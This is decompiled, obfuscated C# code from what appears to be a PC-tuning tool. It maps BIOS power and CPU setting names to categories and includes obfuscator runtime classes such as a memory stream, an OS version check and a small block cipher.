			_000E_001A._0008(dictionary, "Legacy IO Low Latency", (_0006)1, 26);
		}
		if (_0005_2006)
		{
			_000E_001A._0008(dictionary, "Intel C-State", (_0006)0, 27);
			_000E_001A._0008(dictionary, "CPU C States Support", (_0006)0, 27);
			_000E_001A._0008(dictionary, "Enhanced C-states", (_0006)0, 27);
			_000E_001A._0008(dictionary, "CPU C-states", (_0006)0, 27);
			_000E_001A._0008(dictionary, "C states", (_0006)0, 27);
			_000E_001A._0008(dictionary, "C-States Control", (_0006)0, 27);
		}
		if (_000F_2006)
		{
			_000E_001A._0008(dictionary, "Ring Down Bin", (_0006)0, 28);
		}
		if (_0008_200A)
		{
			_000E_001A._0008(dictionary, "CPU VRM Thermal Control", (_0006)0, 29);
		}
		if (_000E_200A)
		{
			_000E_001A._0008(dictionary, "TVB Ratio Clipping", (_0006)0, 30);
			_000E_001A._0008(dictionary, "Enhanced TVB", (_0006)0, 30);
			_000E_001A._0008(dictionary, "Overclocking TVB", (_0006)0, 30);
			_000E_001A._0008(dictionary, "TVB Voltage Optimizations", (_0006)0, 30);
			_000E_001A._0008(dictionary, "Thermal Velocity Boost", (_0006)0, 30);
			_000E_001A._0008(dictionary, "Enhanced Thermal Velocity Boost", (_0006)0, 30);
			_000E_001A._0008(dictionary, "Intel Thermal Velocity Boost Voltage Optimizations", (_0006)0, 30);
		}
		if (_0006_200A)
		{
			_000E_001A._0008(dictionary, "HwP Autonomous EPP Grouping", (_0006)0, 32);
			_000E_001A._0008(dictionary, "HwP Autonomous Per Core P State", (_0006)0, 32);
		}
		if (_0003_200A)
		{
			_000E_001A._0008(dictionary, "Per Core P State OS control mode", (_0006)0, 33);
		}
		if (_0002_200A)
		{
			_000E_001A._0008(dictionary, "MachineCheck", (_0006)0, 34);
		}
		if (_0005_200A)
		{
			_000E_001A._0008(dictionary, "EIST", (_0006)0, 35);
		}
		if (_000F_200A)
		{
			_000E_001A._0008(dictionary, "Race To Halt (RTH)", (_0006)0, 36);
			_000E_001A._0008(dictionary, "Race To Halt", (_0006)0, 36);
		}
		if (_0008_2008)
		{
			_000E_001A._0008(dictionary, "PME SCI", (_0006)0, 37);
			_000E_001A._0008(dictionary, "PCI Express Clock Gating", (_0006)0, 37);
			_000E_001A._0008(dictionary, "USB ecc SMI Enable", (_0006)0, 37);
			_000E_001A._0008(dictionary, "CPU Ratio Extension", (_0006)0, 37);
		}
		if (_000E_2008)
		{
			_000E_001A._0008(dictionary, "Intel(R) Adaptive Boost Technology", (_0006)0, 38);
			_000E_001A._0008(dictionary, "Regulate Frequency by above Threshold", (_0006)0, 38);
		}
		if (_0006_2008)
		{
			_000E_001A._0008(dictionary, "Intel Speed Shift Technology", (_0006)0, 39);
			_000E_001A._0008(dictionary, "Intel(R) Speed Shift Technology Interrupt Control", (_0006)0, 39);
			_000E_001A._0008(dictionary, "Intel(R) SpeedStep(tm)", (_0006)0, 39);
			_000E_001A._0008(dictionary, "Intel(R) Speed Shift Technology", (_0006)0, 39);
		}
		if (_0003_2008)
		{
			_000E_001A._0008(dictionary, "Advanced Error Reporting", (_0006)0, 40);
			_000E_001A._0008(dictionary, "GNA Device (B0:D8:F0)", (_0006)0, 40);
			_000E_001A._0008(dictionary, "PEG0 Max Payload size", (_0006)0, 40);
			_000E_001A._0008(dictionary, "PEG1 Max Payload size", (_0006)0, 40);
			_000E_001A._0008(dictionary, "PEG2 Max Payload size", (_0006)0, 40);
			_000E_001A._0008(dictionary, "PEG3 Max Payload size", (_0006)0, 40);
			_000E_001A._0008(dictionary, "SLP_LAN# Low on DC Power", (_0006)0, 40);
			_000E_001A._0008(dictionary, "Enable 8254 Clock Gate", (_0006)0, 40);
			_000E_001A._0008(dictionary, "USB2 PHY Sus Well Power Gating", (_0006)0, 40);
			_000E_001A._0008(dictionary, "Spread Spectrum Control", (_0006)0, 40);
		}
		if (_0002_2008)
		{
			_000E_001A._0008(dictionary, "DRAM Latency Enhance", (_0006)1, 41);
		}
		if (_0005_2008)
		{
			_000E_001A._0008(dictionary, "Disable Gen2 Pll Shutdown and L1 Controller Power Gating", (_0006)1, 42);
			_000E_001A._0008(dictionary, "Disable Gen2 Pll Shutdown and L1 Controller Power gating", (_0006)1, 42);
		}
		if (_0008_2003)
		{
			_000E_001A._0008(dictionary, "Power Down Mode", (_0006)2, 43);
			_000E_001A._0008(dictionary, "No Power Down", (_0006)2, 43);
			_000E_001A._0008(dictionary, "Power Down Enable", (_0006)2, 43);
			_000E_001A._0008(dictionary, "DDR PowerDown and Idle Counter", (_0006)2, 43);
			_000E_001A._0008(dictionary, "DDR PowerDown", (_0006)2, 43);
		}
		if (_000E_2003)
		{
			_000E_001A._0008(dictionary, "SMT Mode", (_0006)0, 44);
			_000E_001A._0008(dictionary, "SMT Control", (_0006)0, 44);
		}
		if (_0006_2003)
		{
			_000E_001A._0008(dictionary, "TSME", (_0006)0, 45);
		}
		if (_0003_2003)
		{
			_000E_001A._0008(dictionary, "SVM Mode", (_0006)0, 46);
		}
		if (_0002_2003)
		{
			_000E_001A._0008(dictionary, "ACPI D3 Support", (_0006)0, 47);
			_000E_001A._0008(dictionary, "SVM Enable", (_0006)0, 47);
			_000E_001A._0008(dictionary, "ErP Ready", (_0006)0, 47);
		}
		if (_0005_2003)
		{
			_000E_001A._0008(dictionary, "EHCI Hand-off", (_0006)0, 48);
			_000E_001A._0008(dictionary, "XHCI Hand-off", (_0006)0, 48);
		}
		if (_000F_2003)
		{
			_000E_001A._0008(dictionary, "Chipset Power Saving Features", (_0006)0, 49);
		}
		if (_0008_2002)
		{
			_000E_001A._0008(dictionary, "Global C-state Control", (_0006)0, 50);
		}
		if (_000E_2002)
		{
			_000E_001A._0008(dictionary, "Adaptive S4", (_0006)0, 51);
		}
		if (_0006_2002)
		{
			_000E_001A._0008(dictionary, "PCIe Power Management Features", (_0006)0, 52);
		}
		if (_0003_2002)
		{
			_000E_001A._0008(dictionary, "CPPC", (_0006)0, 53);
		}
		if (_0002_2002)
		{
			_000E_001A._0008(dictionary, "CPPC Preferred Cores", (_0006)0, 54);
		}
		if (_0005_2002)
		{
			_000E_001A._0008(dictionary, "CC6 memory region encryption", (_0006)0, 55);
		}
		if (_000F_2002)
		{
			_000E_001A._0008(dictionary, "BankGroupSwapAlt", (_0006)0, 56);
		}
		if (_0008_2007)
		{
			_000E_001A._0008(dictionary, "Core Tuning Config", (_0006)0, 57);
		}
		if (_000E_2007)
		{
			_000E_001A._0008(dictionary, "Local APIC Mode", (_0006)5, 58);
		}
		if (_0006_2007)
		{
			_000E_001A._0008(dictionary, "Opcache Control", (_0006)1, 59);
		}
		if (_0003_2007)
		{
			_000E_001A._0008(dictionary, "Memory Context Restore", (_0006)0, 60);
			_000E_001A._0008(dictionary, "MemoryContextRestore", (_0006)0, 60);
		}
		if (_0002_2007)
		{
			_000E_001A._0008(dictionary, "Latency Under Load (LUL)", (_0006)1, 99);
		}
		return dictionary;
	}

	public static List<KeyValuePair<string, _000E>> _0008(bool _0008)
	{
		List<KeyValuePair<string, _000E>> list = new List<KeyValuePair<string, _000E>>();
		if (_0008)
		{
			list.Add(new KeyValuePair<string, _000E>("PEP ", new _000E
			{
				_0008 = (_0006)4,
				_000E = 31
			}));
		}
		return list;
	}

	public static Dictionary<string, int> _0008(bool _0008)
	{
		Dictionary<string, _000E> dictionary = _000E_001A._0008(_0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, _0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, !_0008, _0002_2007: true);
		Dictionary<string, int> dictionary2 = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
		foreach (KeyValuePair<string, _000E> item in dictionary)
		{
			dictionary2[item.Key] = item.Value._000E;
		}
		return dictionary2;
	}

	public static List<KeyValuePair<string, int>> _0008(bool _0008)
	{
		List<KeyValuePair<string, _000E>> list = _000E_001A._0008(_0008);
		List<KeyValuePair<string, int>> list2 = new List<KeyValuePair<string, int>>();
		foreach (KeyValuePair<string, _000E> item in list)
		{
			list2.Add(new KeyValuePair<string, int>(item.Key, item.Value._000E));
		}
		return list2;
	}
}
[AttributeUsage(AttributeTargets.Class | AttributeTargets.Struct | AttributeTargets.Method | AttributeTargets.Interface | AttributeTargets.Delegate, AllowMultiple = false, Inherited = false)]
[_0005_2000]
internal sealed class _000E_2000 : Attribute
{
	public readonly byte _0008;

	public _000E_2000(byte _0008)
	{
		this._0008 = _0008;
	}
}
internal sealed class _000E_2001 : _0008_2001, IDisposable
{
	private byte[] m__0008;

	private int m__000E;

	private int m__0006;

	private int _0003;

	private int _0002;

	private bool _0005;

	private bool _000F;

	private bool _0008_2001;

	private bool m__000E_2001;

	public _000E_2001()
		: this(0)
	{
	}

	public _000E_2001(int _0008)
	{
		if (_0008 < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		this.m__0008 = new byte[_0008];
		_0002 = _0008;
		_0005 = true;
		_000F = true;
		this.m__000E = 0;
		_0008_2001 = true;
	}

	public _000E_2001(byte[] _0008)
		: this(_0008, _000E: true)
	{
	}

	public _000E_2001(byte[] _0008, bool _000E)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		this.m__0008 = _0008;
		_0003 = (_0002 = _0008.Length);
		_000F = _000E;
		this.m__000E = 0;
		_0008_2001 = true;
	}

	public _000E_2001(byte[] _0008, int _000E, int _0006)
		: this(_0008, _000E, _0006, _0003: true)
	{
	}

	public _000E_2001(byte[] _0008, int _000E, int _0006, bool _0003)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		if (_000E < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0006 < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008.Length - _000E < _0006)
		{
			throw new ArgumentException();
		}
		this.m__0008 = _0008;
		this.m__000E = (this.m__0006 = _000E);
		this._0003 = (_0002 = _000E + _0006);
		_000F = _0003;
		_0005 = false;
		_0008_2001 = true;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_0008()
	{
		return _0008_2001;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_0006()
	{
		return _0008_2001;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_000E()
	{
		return _000F;
	}

	protected override void _0008_2001_2008_2006_2000_0008(bool _0008)
	{
		if (!m__000E_2001)
		{
			if (_0008)
			{
				_0008_2001 = false;
				_000F = false;
				_0005 = false;
			}
			m__000E_2001 = true;
		}
	}

	private bool _0008(int _0008)
	{
		if (_0008 < 0)
		{
			throw new IOException();
		}
		if (_0008 > _0002)
		{
			int num = _0008;
			if (num < 256)
			{
				num = 256;
			}
			if (num < _0002 * 2)
			{
				num = _0002 * 2;
			}
			this._0008(num);
			return true;
		}
		return false;
	}

	public override void _0008_2001_2008_2006_2000_000E()
	{
	}

	internal byte[] _0008()
	{
		return this.m__0008;
	}

	internal void _0008(out int _0008, out int _000E)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		_0008 = this.m__000E;
		_000E = _0003;
	}

	internal int _0008()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		return this.m__0006;
	}

	public int _0008(int _0008)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		int num = _0003 - this.m__0006;
		if (num > _0008)
		{
			num = _0008;
		}
		if (num < 0)
		{
			num = 0;
		}
		this.m__0006 += num;
		return num;
	}

	public int _000E()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		return _0002 - this.m__000E;
	}

	public void _0008(int _0008)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (_0008 == _0002)
		{
			return;
		}
		if (!_0005)
		{
			throw new Exception();
		}
		if (_0008 < _0003)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008 > 0)
		{
			byte[] array = new byte[_0008];
			if (_0003 > 0)
			{
				Buffer.BlockCopy(this.m__0008, 0, array, 0, _0003);
			}
			this.m__0008 = array;
		}
		else
		{
			this.m__0008 = null;
		}
		_0002 = _0008;
	}

	[SpecialName]
	public override long _0008_2001_2008_2006_2000_0008()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		return _0003 - this.m__000E;
	}

	[SpecialName]
	public override long _0008_2001_2008_2006_2000_000E()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		return this.m__0006 - this.m__000E;
	}

	[SpecialName]
	public override void _0008_2001_2008_2006_2000_0008(long _0008)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (_0008 < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008 > int.MaxValue)
		{
			throw new ArgumentOutOfRangeException();
		}
		this.m__0006 = this.m__000E + (int)_0008;
	}

	public override int _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		if (_000E < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0006 < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008.Length - _000E < _0006)
		{
			throw new ArgumentException();
		}
		int num = _0003 - this.m__0006;
		if (num > _0006)
		{
			num = _0006;
		}
		if (num <= 0)
		{
			return 0;
		}
		if (num <= 8)
		{
			int num2 = num;
			while (--num2 >= 0)
			{
				_0008[_000E + num2] = this.m__0008[this.m__0006 + num2];
			}
		}
		else
		{
			Buffer.BlockCopy(this.m__0008, this.m__0006, _0008, _000E, num);
		}
		this.m__0006 += num;
		return num;
	}

	public override int _0008_2001_2008_2006_2000_0008()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (this.m__0006 >= _0003)
		{
			return -1;
		}
		return this.m__0008[this.m__0006++];
	}

	public override long _0008_2001_2008_2006_2000_0008(long _0008, int _000E)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (_0008 > int.MaxValue)
		{
			throw new ArgumentOutOfRangeException();
		}
		switch (_000E)
		{
		case 0:
			if (_0008 < 0)
			{
				throw new IOException();
			}
			this.m__0006 = this.m__000E + (int)_0008;
			break;
		case 1:
			if (_0008 + this.m__0006 < this.m__000E)
			{
				throw new IOException();
			}
			this.m__0006 += (int)_0008;
			break;
		case 2:
			if (_0003 + _0008 < this.m__000E)
			{
				throw new IOException();
			}
			this.m__0006 = _0003 + (int)_0008;
			break;
		default:
			throw new ArgumentException();
		}
		return this.m__0006;
	}

	public override void _0008_2001_2008_2006_2000_000E(long _0008)
	{
		if (!_000F)
		{
			throw new Exception();
		}
		if (_0008 > int.MaxValue)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008 < 0 || _0008 > int.MaxValue - this.m__000E)
		{
			throw new ArgumentOutOfRangeException();
		}
		int num = this.m__000E + (int)_0008;
		if (!this._0008(num) && num > _0003)
		{
			Array.Clear(this.m__0008, _0003, num - _0003);
		}
		_0003 = num;
		if (this.m__0006 > num)
		{
			this.m__0006 = num;
		}
	}

	public byte[] _000E()
	{
		byte[] array = new byte[_0003 - this.m__000E];
		Buffer.BlockCopy(this.m__0008, this.m__000E, array, 0, _0003 - this.m__000E);
		return array;
	}

	public override void _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (!_000F)
		{
			throw new Exception();
		}
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		if (_000E < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0006 < 0)
		{
			throw new ArgumentOutOfRangeException();
		}
		if (_0008.Length - _000E < _0006)
		{
			throw new ArgumentException();
		}
		int num = this.m__0006 + _0006;
		if (num < 0)
		{
			throw new IOException();
		}
		if (num > _0003)
		{
			bool flag = this.m__0006 > _0003;
			if (num > _0002 && this._0008(num))
			{
				flag = false;
			}
			if (flag)
			{
				Array.Clear(this.m__0008, _0003, num - _0003);
			}
			_0003 = num;
		}
		if (_0006 <= 8)
		{
			int num2 = _0006;
			while (--num2 >= 0)
			{
				this.m__0008[this.m__0006 + num2] = _0008[_000E + num2];
			}
		}
		else
		{
			Buffer.BlockCopy(_0008, _000E, this.m__0008, this.m__0006, _0006);
		}
		this.m__0006 = num;
	}

	public override void _0008_2001_2008_2006_2000_0008(byte _0008)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (!_000F)
		{
			throw new Exception();
		}
		if (this.m__0006 >= _0003)
		{
			int num = this.m__0006 + 1;
			bool flag = this.m__0006 > _0003;
			if (num >= _0002 && this._0008(num))
			{
				flag = false;
			}
			if (flag)
			{
				Array.Clear(this.m__0008, _0003, this.m__0006 - _0003);
			}
			_0003 = num;
		}
		this.m__0008[this.m__0006++] = _0008;
	}

	public void _0008(Stream _0008)
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		_0008.Write(this.m__0008, this.m__000E, _0003 - this.m__000E);
	}

	internal int _0006()
	{
		if (!_0008_2001)
		{
			throw new Exception();
		}
		int num = (this.m__0006 += 4);
		if (num > _0003)
		{
			this.m__0006 = _0003;
			throw new Exception();
		}
		return (this.m__0008[num - 1] << 24) | (this.m__0008[num - 2] << 8) | (this.m__0008[num - 3] << 16) | this.m__0008[num - 4];
	}
}
internal static class _000E_2002
{
	private static readonly bool m__0008;

	private static readonly bool m__000E;

	static _000E_2002()
	{
		OperatingSystem oSVersion = Environment.OSVersion;
		_000E_2002.m__0008 = oSVersion.Platform == PlatformID.Win32NT && oSVersion.Version >= new Version(6, 0);
		if (_0008())
		{
			try
			{
				_000E_2002.m__000E = _0008(oSVersion);
			}
			catch
			{
				_000E_2002.m__000E = false;
			}
		}
	}

	public static bool _0008()
	{
		return _000E_2002.m__0008;
	}

	public static bool _000E()
	{
		return _000E_2002.m__000E;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	private static bool _0008(OperatingSystem _0008)
	{
		if (_0008.Platform == PlatformID.Win32NT && _0008.Version < new Version(6, 2, 9200) && Process.GetCurrentProcess().SessionId == 0)
		{
			return false;
		}
		return true;
	}
}
internal sealed class _000E_2003 : _0005
{
	private new sbyte m__0008;

	public _000E_2003()
		: base(17)
	{
	}

	public new sbyte _0008()
	{
		return this.m__0008;
	}

	public void _0008(sbyte _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is byte)
		{
			this._0008((sbyte)(byte)_0008);
		}
		else if (_0008 is short)
		{
			this._0008((sbyte)(short)_0008);
		}
		else if (_0008 is int)
		{
			this._0008((sbyte)(int)_0008);
		}
		else if (_0008 is long)
		{
			this._0008((sbyte)(long)_0008);
		}
		else if (_0008 is ushort)
		{
			this._0008((sbyte)(ushort)_0008);
		}
		else if (_0008 is uint)
		{
			this._0008((sbyte)(uint)_0008);
		}
		else if (_0008 is ulong)
		{
			this._0008((sbyte)(ulong)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((sbyte)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((sbyte)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToSByte(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_000E_2003 obj = new _000E_2003();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToSByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 17:
			this._0008(((_000E_2003)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToSByte(((_0008_0003)_0008)._0008()));
			break;
		case 12:
			this._0008((sbyte)((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008((sbyte)((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((sbyte)((_000F)_0008)._0008());
			break;
		case 16:
			this._0008((sbyte)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008((sbyte)((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((sbyte)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((sbyte)((_0006_200B)_0008)._0008());
			break;
		case 7:
			this._0008(Convert.ToSByte(((_0008_200A)_0008)._0008()));
			break;
		case 0:
			this._0008((sbyte)(int)((_0005_2003)_0008)._0008());
			break;
		case 22:
			this._0008((sbyte)((_000F_2007)_0008)._0008());
			break;
		case 8:
			this._0008((sbyte)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _000E_2004 : _0008_2004
{
	private _0003 m__0008;

	private string _000E;

	private bool _0006;

	public _0003 _0008()
	{
		return this.m__0008;
	}

	public void _0008(_0003 _0008)
	{
		this.m__0008 = _0008;
	}

	public string _0008()
	{
		return _000E;
	}

	public void _0008(string _0008)
	{
		_000E = _0008;
	}

	public bool _0008()
	{
		return _0006;
	}

	public void _0008(bool _0008)
	{
		_0006 = _0008;
	}

	[SpecialName]
	public override byte _0008_2004_2008_2006_2000_0008()
	{
		return 1;
	}
}
internal sealed class _000E_2005
{
	private int m__0008;

	private int m__000E;

	private uint m__0006;

	private uint m__0003;

	private uint _0002;

	private uint _0005;

	public int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	public int _000E()
	{
		return this.m__000E;
	}

	public void _000E(int _0008)
	{
		this.m__000E = _0008;
	}

	public uint _0008()
	{
		return this.m__0006;
	}

	public void _0008(uint _0008)
	{
		this.m__0006 = _0008;
	}

	public uint _000E()
	{
		return this.m__0003;
	}

	public void _000E(uint _0008)
	{
		this.m__0003 = _0008;
	}

	public uint _0006()
	{
		return _0002;
	}

	public void _0006(uint _0008)
	{
		_0002 = _0008;
	}

	public uint _0003()
	{
		return _0005;
	}

	public void _0003(uint _0008)
	{
		_0005 = _0008;
	}
}
internal static class _000E_2006
{
	private static readonly bool m__0008;

	static _000E_2006()
	{
		try
		{
			_000E_2006.m__0008 = Type.GetType(_0006_001A._0008(588430347)) != null;
		}
		catch
		{
			_000E_2006.m__0008 = false;
		}
	}

	public static bool _0008()
	{
		return _000E_2006.m__0008;
	}
}
internal sealed class _000E_2007
{
	private _0002_2009 m__0008;

	private int m__000E;

	private int _0006;

	private int _0003;

	public void _0008(bool _0008, _0002_2009 _000E)
	{
		this.m__0008 = _000E;
		this.m__000E = this.m__0008._0008()._0008();
		this._0008(_000E_2007._0008(this.m__000E, _0008));
		this._000E(_000E_2007._000E(this.m__000E, _0008));
	}

	public int _0008()
	{
		return _0006;
	}

	private void _0008(int _0008)
	{
		_0006 = _0008;
	}

	public int _000E()
	{
		return _0003;
	}

	private void _000E(int _0008)
	{
		_0003 = _0008;
	}

	private static int _0008(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 + 7) / 8;
		}
		return (_0008 - 1) / 8;
	}

	private static int _000E(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 - 1) / 8;
		}
		return (_0008 + 7) / 8;
	}

	public _0005_200B _0008(byte[] _0008, int _000E, int _0006)
	{
		return new _0005_200B(1, _0008, _000E, _0006);
	}

	public int _0008(_0005_200B _0008, byte[] _000E, int _0006)
	{
		int num = this._000E() - _0008._0003();
		Array.Clear(_000E, _0006, num);
		_0006 += num;
		_0008._0008(_000E, _0006);
		return this._000E();
	}

	public _0005_200B _0008(_0005_200B _0008)
	{
		return _0008._0008(this.m__0008._000E(), this.m__0008._0008());
	}
}
internal sealed class _000E_2008 : SymmetricAlgorithm
{
	private sealed class _0008 : ICryptoTransform, IDisposable
	{
		private byte[] m__0008;

		private bool _000E;

		public int InputBlockSize => 4;

		public int OutputBlockSize => 4;

		public bool CanTransformMultipleBlocks => true;

		public bool CanReuseTransform => true;

		public _0008(byte[] _0008, bool _000E)
		{
			this.m__0008 = _0008;
			this._000E = _000E;
		}

		public void Dispose()
		{
		}

		public int TransformBlock(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002)
		{
			if (_0006 % 4 != 0)
			{
				throw new ArgumentOutOfRangeException();
			}
			for (int i = 0; i < _0006; i += 4)
			{
				_000E_2008._0008(this.m__0008, _0008, _000E + i, _0003, _0002 + i, this._000E);
			}
			return _0006;
		}

		public byte[] TransformFinalBlock(byte[] _0008, int _000E, int _0006)
		{
			byte[] array = new byte[_0006];
			TransformBlock(_0008, _000E, _0006, array, 0);
			return array;
		}
	}

	private static byte[] m__0008 = new byte[256]
	{
		163, 215, 9, 131, 248, 72, 246, 244, 179, 33,
		21, 120, 153, 177, 175, 249, 231, 45, 77, 138,
		206, 76, 202, 46, 82, 149, 217, 30, 78, 56,
		68, 40, 10, 223, 2, 160, 23, 241, 96, 104,
		18, 183, 122, 195, 233, 250, 61, 83, 150, 132,
		107, 186, 242, 99, 154, 25, 124, 174, 229, 245,
		247, 22, 106, 162, 57, 182, 123, 15, 193, 147,
		129, 27, 238, 180, 26, 234, 208, 145, 47, 184,
		85, 185, 218, 133, 63, 65, 191, 224, 90, 88,
		128, 95, 102, 11, 216, 144, 53, 213, 192, 167,
		51, 6, 101, 105, 69, 0, 148, 86, 109, 152,
		155, 118, 151, 252, 178, 194, 176, 254, 219, 32,
		225, 235, 214, 228, 221, 71, 74, 29, 66, 237,
		158, 110, 73, 60, 205, 67, 39, 210, 7, 212,
		222, 199, 103, 24, 137, 203, 48, 31, 141, 198,
		143, 170, 200, 116, 220, 201, 93, 92, 49, 164,
		112, 136, 97, 44, 159, 13, 43, 135, 80, 130,
		84, 100, 38, 125, 3, 64, 52, 75, 28, 115,
		209, 196, 253, 59, 204, 251, 127, 171, 230, 62,
		91, 165, 173, 4, 35, 156, 20, 81, 34, 240,
		41, 121, 113, 126, 255, 140, 14, 226, 12, 239,
		188, 114, 117, 111, 55, 161, 236, 211, 142, 98,
		139, 134, 16, 232, 8, 119, 17, 190, 146, 79,
		36, 197, 50, 54, 157, 207, 243, 166, 187, 172,
		94, 108, 169, 19, 87, 37, 181, 227, 189, 168,
		58, 1, 5, 89, 42, 70
	};

	public _000E_2008()
	{
		LegalBlockSizesValue = new KeySizes[1]
		{
			new KeySizes(32, 32, 0)
		};
		LegalKeySizesValue = new KeySizes[1]
		{
			new KeySizes(80, 80, 0)
		};
		BlockSizeValue = 32;
		KeySizeValue = 80;
		ModeValue = CipherMode.ECB;
		PaddingValue = PaddingMode.None;
	}

	public _000E_2008(byte[] _0008)
		: this()
	{
		Key = _0008 ?? throw new ArgumentNullException();
	}

	public override ICryptoTransform CreateDecryptor(byte[] _0008, byte[] _000E)
	{
		return new _0008(_0008, _000E: false);
	}

	public override ICryptoTransform CreateEncryptor(byte[] _0008, byte[] _000E)
	{
		return new _0008(_0008, _000E: true);
	}

	public override void GenerateIV()
	{
		throw new NotImplementedException();
	}

	public override void GenerateKey()
	{
		throw new NotImplementedException();
	}

	private static ushort _0008(byte[] _0008, int _000E, ushort _0006)
	{
		byte b = (byte)(_0006 >> 8);
		byte b2 = (byte)_0006;
		byte b3 = (byte)(_000E_2008.m__0008[b2 ^ _0008[4 * _000E % 10]] ^ b);
		byte b4 = (byte)(_000E_2008.m__0008[b3 ^ _0008[(4 * _000E + 1) % 10]] ^ b2);
		byte b5 = (byte)(_000E_2008.m__0008[b4 ^ _0008[(4 * _000E + 2) % 10]] ^ b3);
		byte b6 = (byte)(_000E_2008.m__0008[b5 ^ _0008[(4 * _000E + 3) % 10]] ^ b4);
		return (ushort)((b5 << 8) + b6);
	}

	private static void _0008(byte[] _0008, byte[] _000E, int _0006, byte[] _0003, int _0002, bool _0005)
	{
		int num;
		int num2;
		if (_0005)
		{
			num = 1;
			num2 = 0;
		}
		else
		{
			num = -1;
			num2 = 23;
		}
		ushort num3 = (ushort)((_000E[_0006] << 8) + _000E[_0006 + 1]);
		ushort num4 = (ushort)((_000E[_0006 + 2] << 8) + _000E[_0006 + 3]);
		for (int i = 0; i < 12; i++)
		{
			num4 ^= (ushort)(_000E_2008._0008(_0008, num2, num3) ^ num2);
			num2 += num;
			num3 ^= (ushort)(_000E_2008._0008(_0008, num2, num4) ^ num2);
			num2 += num;
		}
		_0003[_0002] = (byte)(num4 >> 8);
		_0003[_0002 + 1] = (byte)num4;
		_0003[_0002 + 2] = (byte)(num3 >> 8);
		_0003[_0002 + 3] = (byte)num3;
	}
}
internal sealed class _000E_2009 : _0005
{
	private new long m__0008;

	public _000E_2009()
		: base(13)
	{
	}

	public _000E_2009(long _0008)
		: this()
	{
		this.m__0008 = _0008;
	}

	public new long _0008()
	{
		return this.m__0008;
	}

	public void _0008(long _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is ulong)
		{
			this._0008((long)(ulong)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((long)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((long)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToInt64(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_000E_2009 obj = new _000E_2009();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

